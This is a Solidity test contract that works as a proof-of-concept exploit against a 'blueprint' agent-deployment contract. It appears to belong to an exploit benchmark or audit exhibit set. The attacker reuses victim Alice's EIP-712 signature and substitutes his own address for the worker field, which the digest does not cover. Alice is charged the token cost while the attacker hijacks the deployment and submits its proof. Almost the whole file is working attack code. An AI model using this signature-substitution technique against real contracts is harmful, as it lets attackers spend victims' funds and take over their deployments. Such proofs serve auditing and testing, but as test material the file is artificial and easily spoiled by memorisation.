// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9017_L08_r3 is ExhibitHarness {
    uint256 constant COST = 100e18;
    bytes32 constant PROJ = keccak256("param-substitution-project");
    string constant PROPOSAL = "base64Proposal";
    string constant SERVER = "https://server.example";

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        address alice = vm.addr(0xA11CE);
        mockToken.mint(alice, COST * 2);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address alice = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);

        _victim(alice);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        (bytes memory sig, address signer) = generateSignature(PROJ, PROPOSAL, SERVER);
        assertEq(signer, alice, "signer mismatch");

        uint256 beforeBal = mockToken.balanceOf(alice);

        // Attacker substitutes privateWorkerAddress (not bound in the EIP-712 digest)
        // while reusing Alice's signature; Alice is still charged.
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            PROJ, PROPOSAL, attacker, SERVER, address(mockToken), sig
        );

        (, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorker, attacker, "worker not hijacked");
        assertEq(mockToken.balanceOf(alice), beforeBal - COST, "victim not charged");

        // Attacker (now the deploy worker) can submit proof of deployment.
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(PROJ, requestID, "attackerProof");
        assertEq(blueprint.getDeploymentProof(requestID), "attackerProof", "proof not set");
    }
}
